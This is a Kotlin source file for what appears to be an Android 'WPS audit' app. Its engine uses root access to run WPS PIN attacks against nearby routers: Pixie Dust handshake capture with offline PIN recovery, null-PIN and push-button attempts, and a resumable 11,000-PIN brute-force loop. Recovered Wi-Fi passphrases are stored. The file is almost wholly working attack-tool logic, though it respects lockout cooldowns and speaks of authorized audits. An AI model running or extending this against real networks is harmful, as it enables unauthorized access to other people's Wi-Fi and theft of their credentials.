package com.neko.wpsaudit.wps

import android.content.Context
import android.util.Log
import androidx.room.withTransaction
import com.neko.wpsaudit.core.util.AuditState
import com.neko.wpsaudit.core.util.BruteForceAttemptStatus
import com.neko.wpsaudit.core.util.BruteForceSessionStatus
import com.neko.wpsaudit.core.util.CandidateMethod
import com.neko.wpsaudit.core.util.CandidateStatus
import com.neko.wpsaudit.core.util.LockoutKind
import com.neko.wpsaudit.core.util.PinDatasetLoader
import com.neko.wpsaudit.core.util.TimeFormat
import com.neko.wpsaudit.core.util.toAuditState
import com.neko.wpsaudit.core.util.toCandidateStatus
import com.neko.wpsaudit.core.util.toLockoutKind
import com.neko.wpsaudit.data.db.AppDatabase
import com.neko.wpsaudit.data.db.AuditEntity
import com.neko.wpsaudit.data.db.BruteForceAttemptEntity
import com.neko.wpsaudit.data.db.BruteForceSessionEntity
import com.neko.wpsaudit.data.db.CandidateEntity
import com.neko.wpsaudit.data.db.RouterEntity
import com.neko.wpsaudit.data.repo.AuditRepository
import com.neko.wpsaudit.data.repo.BruteForceRepository
import com.neko.wpsaudit.data.repo.RequeueResult
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.CoroutineStart
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.NonCancellable
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.delay
import kotlinx.coroutines.ensureActive
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.flow.update
import kotlinx.coroutines.launch
import kotlinx.coroutines.sync.Mutex
import java.util.concurrent.atomic.AtomicLong
import kotlinx.coroutines.sync.withLock
import kotlinx.coroutines.withContext
import kotlinx.coroutines.withTimeoutOrNull
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.atomic.AtomicBoolean

data class ScanOutcome(
    val success: Boolean,
    val count: Int,
    val error: String?,
)

sealed interface EngineActionResult {
    data class Accepted(val message: String? = null) : EngineActionResult
    data class Rejected(val message: String) : EngineActionResult
}

class WpsEngine(
    private val context: Context,
    private val db: AppDatabase,
    private val repository: AuditRepository,
    private val bruteForceRepository: BruteForceRepository,
    private val assets: WpsAssets,
    private val rootShell: RootShell,
    private val recorder: AuditStateRecorder,
) {
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val runMutex = Mutex()
    private val activeJobs = ConcurrentHashMap<Long, Job>()
    private val bruteForceJobIdCounter = AtomicLong(0)
    private val bruteForceJobIds = ConcurrentHashMap<String, Long>()
    private val recoveryDone = CompletableDeferred<Unit>()
    private val recoveryStarted = AtomicBoolean(false)

    private val _liveLogs = MutableStateFlow<Map<Long, List<String>>>(emptyMap())
    val liveLogs: StateFlow<Map<Long, List<String>>> = _liveLogs.asStateFlow()

    private val _passphrases = MutableStateFlow<Map<Long, String>>(emptyMap())
    val passphrases: StateFlow<Map<Long, String>> = _passphrases.asStateFlow()

    private val attemptRunner = WpsAttemptRunner(assets, rootShell) { auditId, message, force ->
        appendLog(auditId, message, force)
    }

    fun launchRecovery() {
        if (!recoveryStarted.compareAndSet(false, true)) return
        scope.launch {
            try {
                recoverOnLaunch()
            } catch (e: Exception) {
                Log.e(TAG, "Recovery failed", e)
            } finally {
                recoveryDone.complete(Unit)
            }
        }
    }

    suspend fun awaitRecovery() {
        if (!recoveryStarted.get()) launchRecovery()
        recoveryDone.await()
    }

    private suspend fun recoverOnLaunch() {
        assets.ensureExtracted()
        val running = db.auditDao().getRunningAudits()
        if (running.isNotEmpty()) {
            attemptRunner.cleanupSupplicant()
            rootShell.run("svc wifi enable", 5_000L)
            val now = System.currentTimeMillis()
            running.forEach { audit ->
                db.withTransaction {
                    db.candidateDao().markInFlightInterrupted(
                        audit.id,
                        "App process ended while this PIN was in flight. Outcome unknown; marked INTERRUPTED_UNKNOWN on next launch and not retried automatically. Manual requeue is allowed.",
                        now,
                    )
                    val candidates = db.candidateDao().getCandidates(audit.id)
                    db.auditDao().update(
                        audit.copy(
                            state = AuditState.INTERRUPTED.name,
                            finishedAtMs = now,
                            currentCandidateId = null,
                            currentPin = null,
                            currentMethod = null,
                            currentLabel = null,
                            stopReason = "Process interrupted",
                            stateExplanation = "The app closed while this audit was running (recovered ${TimeFormat.formatDateTime(now)}). " +
                                "The in-flight PIN is marked INTERRUPTED_UNKNOWN and will not be retried silently. " +
                                "Pending candidates remain available for explicit manual resume; an interrupted candidate can be explicitly requeued.",
                            totalCandidates = candidates.size,
                            finishedCandidates = candidates.count { it.status.toCandidateStatus().isTerminal },
                        ),
                    )
                }
            }
        }
        repository.refreshExpiredCooldowns()
    }

    private fun appendLog(auditId: Long, message: String, force: Boolean) {
        val cleaned = message.trim().replace(Regex("\\s+"), " ").take(260)
        if (cleaned.isEmpty()) return
        if (!force && !WpsAttemptLogParser.isInterestingLogLine(cleaned)) return
        val line = "${TimeFormat.formatClock(System.currentTimeMillis())}  $cleaned"
        _liveLogs.update { map ->
            val updated = (map[auditId].orEmpty() + line).takeLast(MAX_LIVE_LOG_LINES)
            map + (auditId to updated)
        }
    }

    private fun storePassphrase(auditId: Long, passphrase: String) {
        _passphrases.update { it + (auditId to passphrase) }
    }

    suspend fun scanNetworks(): ScanOutcome {
        awaitRecovery()
        return try {
            assets.ensureExtracted()
            val result = rootShell.run("sh ${shQuote(assets.scriptPath("scan.sh"))}", timeoutMs = 35_000L)
            val parsed = ScanParser.parse(result.output)
            if (parsed.isEmpty()) {
                val detail = result.output.lineSequence()
                    .map { it.trim() }
                    .filter { it.isNotEmpty() }
                    .toList()
                    .takeLast(4)
                    .joinToString(" | ")
                ScanOutcome(
                    success = false,
                    count = 0,
                    error = when {
                        result.timedOut -> "Scan timed out waiting for root/iw output."
                        detail.isNotEmpty() -> "No scan results parsed. Engine output: ${detail.take(260)}"
                        else -> "No Wi-Fi scan results returned. Grant root access when prompted and ensure Wi-Fi is enabled."
                    },
                )
            } else {
                repository.upsertScanResults(parsed)
                ScanOutcome(success = true, count = parsed.size, error = null)
            }
        } catch (e: Exception) {
            ScanOutcome(success = false, count = 0, error = e.message ?: "Scan failed")
        }
    }

    fun startAudit(auditId: Long): Boolean {
        if (activeJobs[auditId]?.isActive == true) return true
        if (activeJobs.entries.any { it.key != auditId && it.value.isActive }) return false
        val job = scope.launch(start = CoroutineStart.LAZY) {
            awaitRecovery()
            try {
                runAudit(auditId)
            } finally {
                activeJobs.remove(auditId)
            }
        }
        activeJobs[auditId] = job
        job.start()
        return true
    }

    /**
     * Starts a brute force sequence for a BSSID. Uses the built-in 11,000-PIN
     * dataset. Resumes from the last persisted position if a session already
     * exists. Only one brute force sequence may run at a time.
     */
    fun startBruteForce(bssid: String): Boolean {
        if (activeJobs.entries.any { it.value.isActive }) return false
        val jobId = bruteForceJobIdCounter.incrementAndGet()
        bruteForceJobIds[bssid] = jobId
        if (activeJobs[jobId]?.isActive == true) return true
        val job = scope.launch(start = CoroutineStart.LAZY) {
            awaitRecovery()
            try {
                runBruteForce(bssid, jobId)
            } finally {
                activeJobs.remove(jobId)
                bruteForceJobIds.remove(bssid)
            }
        }
        activeJobs[jobId] = job
        job.start()
        return true
    }

    suspend fun stopBruteForce(bssid: String) {
        awaitRecovery()
        val jobId = bruteForceJobIds[bssid] ?: return
        val job = activeJobs[jobId]
        if (job != null && job.isActive) {
            attemptRunner.killActiveProcess(jobId)
            job.cancel()
            withTimeoutOrNull(6_000L) { job.join() }
        }
        val session = db.bruteForceSessionDao().getSession(bssid)
        if (session != null && session.status == BruteForceSessionStatus.RUNNING.name) {
            withContext(NonCancellable) {
                // Update progress counters to reflect where we stopped
                bruteForceRepository.updateProgress(
                    bssid = bssid,
                    currentPinIndex = session.currentPinIndex,
                    pinsAttempted = session.pinsAttempted,
                    pinsSucceeded = session.pinsSucceeded,
                    pinsFailed = session.pinsFailed,
                    now = System.currentTimeMillis(),
                )
                bruteForceRepository.stopSession(bssid)
            }
            attemptRunner.cleanupSupplicant()
            rootShell.run("svc wifi enable", 5_000L)
        }
    }

    suspend fun stopAudit(auditId: Long) {
        awaitRecovery()
        val job = activeJobs[auditId]
        if (job != null && job.isActive) {
            attemptRunner.killActiveProcess(auditId)
            job.cancel()
            withTimeoutOrNull(6_000L) { job.join() }
            val after = db.auditDao().getAudit(auditId)
            if (after != null && after.state == AuditState.RUNNING.name) {
                withContext(NonCancellable) { recorder.stopRunningAudit(auditId) }
                attemptRunner.cleanupSupplicant()
                rootShell.run("svc wifi enable", 5_000L)
            }
        } else {
            val audit = db.auditDao().getAudit(auditId)
            if (audit?.state == AuditState.RUNNING.name) {
                withContext(NonCancellable) { recorder.stopRunningAudit(auditId) }
                rootShell.run("svc wifi enable", 5_000L)
            } else if (audit != null) {
                repository.stopInactiveAudit(auditId)
            }
        }
    }

    suspend fun resumeAudit(auditId: Long, allowAnyStateWithPending: Boolean = false): EngineActionResult {
        awaitRecovery()
        val now = System.currentTimeMillis()
        val audit = repository.getAudit(auditId)
            ?: return EngineActionResult.Rejected("Audit not found.")
        val router = repository.getRouter(audit.bssid)
            ?: return EngineActionResult.Rejected("Router profile not found. Scan again before resuming.")
        val state = audit.state.toAuditState()
        if (state == AuditState.RUNNING) return EngineActionResult.Rejected("Audit is already running.")
        if (state == AuditState.SUCCESS) return EngineActionResult.Rejected("Audit already succeeded; no resume is needed.")
        if (state == AuditState.LOCKED) {
            val until = audit.cooldownUntilMs ?: router.lockoutUntilMs ?: 0L
            if (until > now) {
                return EngineActionResult.Rejected(
                    "Cooldown still active (${TimeFormat.formatCountdown(until - now)} remaining). " +
                        "Resume is allowed only after expiry and an explicit user action.",
                )
            }
        }
        val routerUntil = router.lockoutUntilMs
        if (routerUntil != null && routerUntil > now) {
            return EngineActionResult.Rejected(
                "Router cooldown still active (${TimeFormat.formatCountdown(routerUntil - now)} remaining). No background probing is performed.",
            )
        }
        val allowed = when (state) {
            AuditState.LOCKED, AuditState.COOLDOWN_EXPIRED, AuditState.INTERRUPTED -> true
            AuditState.FAILED, AuditState.STOPPED -> allowAnyStateWithPending
            else -> false
        }
        if (!allowed) {
            return EngineActionResult.Rejected("This audit cannot be resumed from state ${state.name}.")
        }
        val candidates = db.candidateDao().getCandidates(auditId)
        if (candidates.none { it.status.toCandidateStatus() == CandidateStatus.PENDING }) {
            return EngineActionResult.Rejected(
                "No pending candidates remain. Requeue an interrupted or unverified candidate explicitly, or start a new authorized audit.",
            )
        }
        if (activeJobs[auditId]?.isActive == true) return EngineActionResult.Rejected("Audit is already running.")
        if (activeJobs.entries.any { it.key != auditId && it.value.isActive }) {
            return EngineActionResult.Rejected("Another audit is currently using the WPS engine. Wait for it to finish or stop it first.")
        }
        val explanation = when (state) {
            AuditState.LOCKED, AuditState.COOLDOWN_EXPIRED ->
                "Resumed explicitly by user at ${TimeFormat.formatDateTime(now)} after cooldown expiry. " +
                    "The lockout event and cooldown length remain recorded in lockout history."
            AuditState.INTERRUPTED ->
                "Resumed explicitly by user at ${TimeFormat.formatDateTime(now)}. " +
                    "Interrupted candidates remain excluded unless manually requeued."
            else ->
                "Resumed explicitly by user at ${TimeFormat.formatDateTime(now)} after a manual candidate requeue."
        }
        db.withTransaction {
            db.routerDao().clearLockout(audit.bssid, now)
            db.auditDao().update(
                audit.copy(
                    state = AuditState.RUNNING.name,
                    finishedAtMs = null,
                    cooldownUntilMs = null,
                    currentCandidateId = null,
                    currentPin = null,
                    currentMethod = null,
                    currentLabel = null,
                    stopReason = null,
                    stateExplanation = explanation,
                    consecutiveTimeouts = 0,
                ),
            )
        }
        if (!startAudit(auditId)) {
            return EngineActionResult.Rejected("Unable to launch the WPS engine; another audit may already be running.")
        }
        return EngineActionResult.Accepted()
    }

    suspend fun requeueAndResume(auditId: Long, candidateId: Long): EngineActionResult {
        awaitRecovery()
        return when (val result = repository.requeueCandidate(auditId, candidateId)) {
            is RequeueResult.Rejected -> EngineActionResult.Rejected(result.message)
            is RequeueResult.Requeued -> {
                repository.markCooldownExpiredIfNeeded(auditId)
                resumeAudit(auditId, allowAnyStateWithPending = true)
            }
        }
    }

    suspend fun resetAllData() {
        awaitRecovery()
        activeJobs.keys.toList().forEach { stopAudit(it) }
        attemptRunner.cleanupSupplicant()
        repository.clearAllData()
        _liveLogs.value = emptyMap()
        _passphrases.value = emptyMap()
    }

    fun passphraseFor(auditId: Long): String? = _passphrases.value[auditId]

    private suspend fun runAudit(auditId: Long) = runMutex.withLock {
        val initial = db.auditDao().getAudit(auditId) ?: return@withLock
        if (initial.state.toAuditState() != AuditState.RUNNING) return@withLock
        val startNow = System.currentTimeMillis()
        _liveLogs.update { map ->
            if (initial.physicalAttempts == 0) {
                map + (auditId to emptyList())
            } else {
                map + (auditId to (map[auditId].orEmpty() + "${TimeFormat.formatClock(startNow)}  ── explicit resume ──"))
            }
        }
        appendLog(auditId, "Starting root WPS engine sequence for ${initial.ssid} (${initial.bssid})", true)
        var wifiDisabled = false
        try {
            assets.ensureExtracted()
            val disable = rootShell.run("svc wifi disable", 5_000L)
            wifiDisabled = true
            appendLog(auditId, "Framework Wi-Fi disabled for engine (exit=${disable.exitCode}); waiting for wlan0 release.", true)
            delay(1_800L)
            while (true) {
                currentCoroutineContext().ensureActive()
                val audit = db.auditDao().getAudit(auditId) ?: break
                if (audit.state.toAuditState() != AuditState.RUNNING) break
                val router = repository.getRouter(audit.bssid)
                if (router == null) {
                    recorder.interruptUnexpected(auditId, "Router profile disappeared before the attempt.")
                    break
                }
                val routerLockUntil = router.lockoutUntilMs
                if (routerLockUntil != null && routerLockUntil > System.currentTimeMillis()) {
                    recorder.triggerLockout(
                        auditId = auditId,
                        kind = router.lockoutKind.toLockoutKind() ?: LockoutKind.EXPLICIT,
                        sourceCandidate = null,
                        detail = "Existing per-router cooldown was still active; refused to probe.",
                        now = System.currentTimeMillis(),
                    )
                    break
                }
                val candidates = db.candidateDao().getCandidates(auditId)
                val next = candidates.firstOrNull { it.status.toCandidateStatus() == CandidateStatus.PENDING }
                if (next == null) {
                    recorder.finalizeExhausted(auditId)
                    break
                }
                val known = db.candidateDao().findKnownFailurePin(audit.bssid, next.pin)
                if (known != null) {
                    val now = System.currentTimeMillis()
                    db.candidateDao().update(
                        next.copy(
                            status = CandidateStatus.SKIPPED_KNOWN_FAILURE.name,
                            explanation = "Skipped at execution time: PIN ${next.pin} is already a known failure on this router (via ${known.method}). Known failures are never repeated automatically.",
                            finishedAtMs = now,
                        ),
                    )
                    val afterSkip = db.candidateDao().getCandidates(auditId)
                    db.auditDao().update(
                        audit.copy(
                            totalCandidates = afterSkip.size,
                            finishedCandidates = afterSkip.count { it.status.toCandidateStatus().isTerminal },
                        ),
                    )
                    continue
                }
                val started = System.currentTimeMillis()
                val inFlight = next.copy(
                    status = CandidateStatus.IN_FLIGHT.name,
                    startedAtMs = started,
                    finishedAtMs = null,
                    explanation = null,
                    wasPhysicalAttempt = true,
                    wpsMessage = null,
                    configError = null,
                )
                db.candidateDao().update(inFlight)
                db.auditDao().update(
                    audit.copy(
                        currentCandidateId = inFlight.id,
                        currentPin = inFlight.pin,
                        currentMethod = inFlight.method,
                        currentLabel = inFlight.label,
                        physicalAttempts = audit.physicalAttempts + 1,
                    ),
                )
                appendLog(auditId, "Attempting ${inFlight.label} → ${inFlight.pin}", true)
                val method = CandidateMethod.entries.firstOrNull { it.name == inFlight.method }
                    ?: CandidateMethod.MANUAL_PIN
                val directive = when (method) {
                    CandidateMethod.PIXIE_DUST -> executePixieCandidate(auditId, inFlight, router)
                    CandidateMethod.PBC -> executePbcCandidate(auditId, inFlight, router)
                    else -> executePinCandidate(auditId, inFlight, router)
                }
                if (directive == LoopDirective.STOP) break
            }
        } catch (ce: CancellationException) {
            withContext(NonCancellable) { recorder.stopRunningAudit(auditId) }
            throw ce
        } catch (e: Exception) {
            withContext(NonCancellable) {
                recorder.interruptUnexpected(auditId, e.message ?: e.javaClass.simpleName)
            }
        } finally {
            withContext(NonCancellable) {
                attemptRunner.killActiveProcess(auditId)
                attemptRunner.cleanupSupplicant()
                if (wifiDisabled) {
                    val restore = rootShell.run("svc wifi enable", 5_000L)
                    appendLog(auditId, "Engine sequence ended; Wi-Fi restore requested (exit=${restore.exitCode}).", true)
                }
            }
        }
    }

    private suspend fun executePinCandidate(
        auditId: Long,
        candidate: CandidateEntity,
        router: RouterEntity,
    ): LoopDirective {
        val method = CandidateMethod.entries.firstOrNull { it.name == candidate.method }
        val nullPin = method == CandidateMethod.NULL_PIN
        val pinArg = if (nullPin) "" else (candidate.wirePin ?: candidate.pin)
        val mode = if (nullPin) "NULL" else "PIN"
        val result = attemptRunner.runWps(
            auditId = auditId,
            bssid = candidate.bssid,
            pinArg = pinArg,
            pinMode = mode,
            pbc = false,
            timeoutMs = ATTEMPT_TIMEOUT_MS,
            capturePixie = false,
        )
        currentCoroutineContext().ensureActive()
        val outcome = result.outcome
        if (outcome.status == CandidateStatus.SUCCESS) {
            outcome.passphrase?.let { storePassphrase(auditId, it) }
        }
        return recorder.applyOutcome(auditId, candidate, router, outcome, countTimeouts = true)
    }

    private suspend fun executePbcCandidate(
        auditId: Long,
        candidate: CandidateEntity,
        router: RouterEntity,
    ): LoopDirective {
        appendLog(
            auditId,
            "Push-button pairing started for ${candidate.bssid}. Press the physical WPS button on the router now (60s window).",
            true,
        )
        val result = attemptRunner.runWps(
            auditId = auditId,
            bssid = candidate.bssid,
            pinArg = "-",
            pinMode = "PIN",
            pbc = true,
            timeoutMs = PBC_TIMEOUT_MS,
            capturePixie = false,
        )
        currentCoroutineContext().ensureActive()
        var outcome = result.outcome
        if (outcome.status == CandidateStatus.SUCCESS) {
            outcome.passphrase?.let { storePassphrase(auditId, it) }
        }
        if (outcome.timedOut) {
            outcome = AttemptOutcome(
                status = CandidateStatus.UNSUPPORTED,
                explanation = "PBC window timed out after 60 seconds without a confirmed credential. " +
                    "Ensure the router's physical WPS button was pressed during the window; PBC is not retried automatically.",
                wpsMessage = outcome.wpsMessage,
                configError = outcome.configError,
                timedOut = false,
                fatalUnsupported = false,
            )
        }
        return recorder.applyOutcome(auditId, candidate, router, outcome, countTimeouts = false)
    }

    private suspend fun executePixieCandidate(
        auditId: Long,
        candidate: CandidateEntity,
        router: RouterEntity,
    ): LoopDirective {
        val probePin = candidate.wirePin ?: candidate.pin
        val probe = attemptRunner.runWps(
            auditId = auditId,
            bssid = candidate.bssid,
            pinArg = probePin,
            pinMode = "PIN",
            pbc = false,
            timeoutMs = ATTEMPT_TIMEOUT_MS,
            capturePixie = true,
        )
        currentCoroutineContext().ensureActive()
        val probeOutcome = probe.outcome
        if (probeOutcome.status == CandidateStatus.SUCCESS) {
            probeOutcome.passphrase?.let { storePassphrase(auditId, it) }
            return recorder.applyOutcome(auditId, candidate, router, probeOutcome, countTimeouts = true)
        }
        if (probeOutcome.lockoutKind != null || probeOutcome.timedOut || probeOutcome.status == CandidateStatus.UNSUPPORTED) {
            return recorder.applyOutcome(auditId, candidate, router, probeOutcome, countTimeouts = true)
        }
        val pixieNote = if (probe.pixieData == null) {
            " Pixie Dust: probe exchange lacked one or more handshake fields (Enrollee Nonce, DH keys, AuthKey, E-Hash1/2), so offline recovery was unavailable."
        } else {
            " Pixie Dust: captured probe handshake values for offline recovery."
        }
        val recordedProbe = probeOutcome.copy(explanation = probeOutcome.explanation + pixieNote)
        val directive = recorder.applyOutcome(auditId, candidate, router, recordedProbe, countTimeouts = false)
        if (directive == LoopDirective.STOP) return LoopDirective.STOP
        val data = probe.pixieData ?: return LoopDirective.CONTINUE

        appendLog(auditId, "Running pixiedust offline against captured M1–M3 values...", true)
        val offlineOutput = attemptRunner.runPixieOffline(auditId, data)
        currentCoroutineContext().ensureActive()
        val recovered = PixieOutputParser.parsePin(offlineOutput)
        if (recovered == null) {
            appendProbeNote(
                auditId,
                candidate.id,
                " Offline pixiedust did not recover a valid PIN (router likely uses a strong RNG or handshake data was incomplete).",
            )
            return LoopDirective.CONTINUE
        }
        val currentAudit = db.auditDao().getAudit(auditId) ?: return LoopDirective.STOP
        if (currentAudit.state != AuditState.RUNNING.name) return LoopDirective.STOP
        val known = db.candidateDao().findKnownFailurePin(candidate.bssid, recovered)
        val existing = db.candidateDao().getCandidates(auditId)
        val nextOrder = (existing.maxOfOrNull { it.orderIndex } ?: 0) + 1
        val recoveredCandidate = CandidateEntity(
            auditId = auditId,
            bssid = candidate.bssid,
            orderIndex = nextOrder,
            pin = recovered,
            wirePin = recovered,
            method = CandidateMethod.PIXIE_DUST.name,
            label = "Pixie Dust recovered PIN",
            priority = candidate.priority,
            previouslySucceeded = false,
            status = if (known != null) CandidateStatus.SKIPPED_KNOWN_FAILURE.name else CandidateStatus.PENDING.name,
            explanation = if (known != null) {
                "Pixie Dust recovered PIN $recovered offline, but it is a known failure on this router (via ${known.method} at ${TimeFormat.formatShort(known.finishedAtMs)}); not repeated automatically."
            } else {
                "Recovered offline by Pixie Dust from probe ${candidate.pin}; queued for one explicit verification."
            },
            finishedAtMs = if (known != null) System.currentTimeMillis() else null,
            wasPhysicalAttempt = false,
        )
        val recoveredId = db.candidateDao().insert(recoveredCandidate)
        syncCounts(auditId)
        appendLog(auditId, "Pixie Dust recovered PIN $recovered offline from probe ${candidate.pin}.", true)
        if (known != null) {
            appendProbeNote(
                auditId,
                candidate.id,
                " Offline Pixie Dust recovered $recovered, but that PIN is already a known failure and was not repeated.",
            )
            return LoopDirective.CONTINUE
        }
        val inserted = db.candidateDao().getCandidate(recoveredId) ?: return LoopDirective.CONTINUE
        val started = System.currentTimeMillis()
        val inFlight = inserted.copy(
            status = CandidateStatus.IN_FLIGHT.name,
            startedAtMs = started,
            finishedAtMs = null,
            explanation = "Testing PIN recovered offline by Pixie Dust.",
            wasPhysicalAttempt = true,
        )
        db.candidateDao().update(inFlight)
        val auditNow = db.auditDao().getAudit(auditId) ?: return LoopDirective.STOP
        db.auditDao().update(
            auditNow.copy(
                currentCandidateId = inFlight.id,
                currentPin = inFlight.pin,
                currentMethod = inFlight.method,
                currentLabel = inFlight.label,
                physicalAttempts = auditNow.physicalAttempts + 1,
            ),
        )
        appendLog(auditId, "Testing Pixie Dust recovered PIN $recovered...", true)
        val second = attemptRunner.runWps(
            auditId = auditId,
            bssid = inFlight.bssid,
            pinArg = recovered,
            pinMode = "PIN",
            pbc = false,
            timeoutMs = ATTEMPT_TIMEOUT_MS,
            capturePixie = false,
        )
        currentCoroutineContext().ensureActive()
        if (second.outcome.status == CandidateStatus.SUCCESS) {
            second.outcome.passphrase?.let { storePassphrase(auditId, it) }
        }
        return recorder.applyOutcome(auditId, inFlight, router, second.outcome, countTimeouts = true)
    }

    /**
     * Runs the built-in 11,000-PIN brute force sequence for a BSSID.
     * Persists progress after every attempt. Stops immediately on lockout or success.
     */
    private suspend fun runBruteForce(bssid: String, jobId: Long) = runMutex.withLock {
        val session = db.bruteForceSessionDao().getSession(bssid) ?: return@withLock
        val router = db.routerDao().getRouter(bssid) ?: return@withLock
        val now = System.currentTimeMillis()

        // Ensure session is RUNNING
        if (session.status != BruteForceSessionStatus.RUNNING.name) {
            return@withLock
        }

        val pins = PinDatasetLoader.loadBruteForcePins(context)
        val totalPinCount = pins.size
        val startIndex = session.currentPinIndex.coerceIn(0, totalPinCount - 1)

        _liveLogs.update { map ->
            val key = jobId
            map + (key to (map[key].orEmpty() + "${TimeFormat.formatClock(now)}  ── Brute force: $totalPinCount PIN sequence ──"))
        }

        var wifiDisabled = false
        try {
            assets.ensureExtracted()
            val disable = rootShell.run("svc wifi disable", 5_000L)
            wifiDisabled = true
            appendLog(jobId, "Framework Wi-Fi disabled for brute force (exit=${disable.exitCode}); waiting for wlan0 release.", true)
            delay(1_800L)

            var currentIndex = startIndex
            var pinsAttempted = session.pinsAttempted
            var pinsSucceeded = session.pinsSucceeded
            var pinsFailed = session.pinsFailed

            while (currentIndex < totalPinCount) {
                currentCoroutineContext().ensureActive()

                // Re-check session state (may have been stopped externally)
                val freshSession = db.bruteForceSessionDao().getSession(bssid) ?: break
                if (freshSession.status != BruteForceSessionStatus.RUNNING.name) break

                // Check router cooldown
                val freshRouter = db.routerDao().getRouter(bssid)
                val routerLockUntil = freshRouter?.lockoutUntilMs
                if (routerLockUntil != null && routerLockUntil > System.currentTimeMillis()) {
                    withContext(NonCancellable) {
                        bruteForceRepository.recordLockout(
                            bssid = bssid,
                            ssid = router.ssid,
                            cooldownUntilMs = routerLockUntil,
                            lockoutKind = freshRouter.lockoutKind ?: BruteForceSessionStatus.LOCKED.name,
                            detectedAtMs = freshRouter.lockoutDetectedAtMs ?: System.currentTimeMillis(),
                            now = System.currentTimeMillis(),
                        )
                    }
                    break
                }

                val pin = pins[currentIndex]
                val attemptedAt = System.currentTimeMillis()

                // Mark attempt as in progress
                withContext(NonCancellable) {
                    bruteForceRepository.markAttemptInProgress(bssid, currentIndex, pin, attemptedAt)
                }

                appendLog(jobId, "Brute force attempt #${currentIndex + 1}/$totalPinCount → PIN $pin", true)

                // Run WPS attempt for this PIN
                val result = attemptRunner.runWps(
                    auditId = jobId,
                    bssid = bssid,
                    pinArg = pin,
                    pinMode = "PIN",
                    pbc = false,
                    timeoutMs = ATTEMPT_TIMEOUT_MS,
                    capturePixie = false,
                )
                currentCoroutineContext().ensureActive()

                val outcome = result.outcome
                val finishedAt = System.currentTimeMillis()
                pinsAttempted++

                when {
                    outcome.status == CandidateStatus.SUCCESS -> {
                        outcome.passphrase?.let { storePassphrase(jobId, it) }
                        withContext(NonCancellable) {
                            bruteForceRepository.recordSuccess(bssid, currentIndex, pin, finishedAt)
                            bruteForceRepository.recordSessionSuccess(bssid, pin, CandidateMethod.BRUTE_FORCE.name, finishedAt)
                        }
                        pinsSucceeded++
                        appendLog(jobId, "Brute force SUCCESS: PIN $pin recovered for $bssid", true)
                        break
                    }
                    outcome.lockoutKind != null -> {
                        withContext(NonCancellable) {
                            bruteForceRepository.recordFailureLockout(bssid, currentIndex, outcome.configError, finishedAt)
                            bruteForceRepository.recordLockout(
                                bssid = bssid,
                                ssid = router.ssid,
                                cooldownUntilMs = System.currentTimeMillis() + (freshRouter?.cooldownSeconds ?: 300) * 1000L,
                                lockoutKind = outcome.lockoutKind.toString(),
                                detectedAtMs = finishedAt,
                                now = finishedAt,
                            )
                        }
                        pinsFailed++
                        appendLog(jobId, "Brute force LOCKOUT detected at PIN $pin; stopping.", true)
                        break
                    }
                    outcome.timedOut -> {
                        // Count consecutive timeouts; stop as SUSPECTED_LOCKED after 3
                        // For simplicity, treat timeout as failure and continue
                        withContext(NonCancellable) {
                            bruteForceRepository.recordFailure(bssid, currentIndex, outcome.configError, finishedAt)
                        }
                        pinsFailed++
                        currentIndex++
                        continue
                    }
                    else -> {
                        withContext(NonCancellable) {
                            bruteForceRepository.recordFailure(bssid, currentIndex, outcome.configError, finishedAt)
                        }
                        pinsFailed++
                        currentIndex++
                    }
                }

                // Update session progress after each attempt
                withContext(NonCancellable) {
                    bruteForceRepository.updateProgress(
                        bssid = bssid,
                        currentPinIndex = currentIndex + 1,
                        pinsAttempted = pinsAttempted,
                        pinsSucceeded = pinsSucceeded,
                        pinsFailed = pinsFailed,
                        now = finishedAt,
                    )
                }
            }

            // If we exhausted the sequence without success
            if (currentIndex >= totalPinCount) {
                val freshSession = db.bruteForceSessionDao().getSession(bssid) ?: return@withLock
                if (freshSession.status == BruteForceSessionStatus.RUNNING.name) {
                    withContext(NonCancellable) {
                        bruteForceRepository.stopSession(bssid)
                    }
                    appendLog(jobId, "Brute force sequence exhausted without success.", true)
                }
            }
        } catch (ce: CancellationException) {
            withContext(NonCancellable) { bruteForceRepository.stopSession(bssid) }
            throw ce
        } catch (e: Exception) {
            withContext(NonCancellable) {
                bruteForceRepository.stopSession(bssid)
            }
        } finally {
            withContext(NonCancellable) {
                attemptRunner.killActiveProcess(jobId)
                attemptRunner.cleanupSupplicant()
                if (wifiDisabled) {
                    val restore = rootShell.run("svc wifi enable", 5_000L)
                    appendLog(jobId, "Brute force sequence ended; Wi-Fi restore requested (exit=${restore.exitCode}).", true)
                }
            }
        }
    }

    private suspend fun appendProbeNote(auditId: Long, candidateId: Long, note: String) {
        val audit = db.auditDao().getAudit(auditId) ?: return
        if (audit.state != AuditState.RUNNING.name) return
        val freshProbe = db.candidateDao().getCandidate(candidateId) ?: return
        db.candidateDao().update(freshProbe.copy(explanation = freshProbe.explanation.orEmpty() + note))
    }

    private suspend fun syncCounts(auditId: Long) {
        val audit = db.auditDao().getAudit(auditId) ?: return
        val candidates = db.candidateDao().getCandidates(auditId)
        db.auditDao().update(
            audit.copy(
                totalCandidates = candidates.size,
                finishedCandidates = candidates.count { it.status.toCandidateStatus().isTerminal },
            ),
        )
    }

    private fun shQuote(value: String): String = "'" + value.replace("'", "'\\''") + "'"

    companion object {
        private const val TAG = "WpsEngine"
        private const val MAX_LIVE_LOG_LINES = 260
        private const val ATTEMPT_TIMEOUT_MS = 15_000L
        private const val PBC_TIMEOUT_MS = 60_000L
    }
}
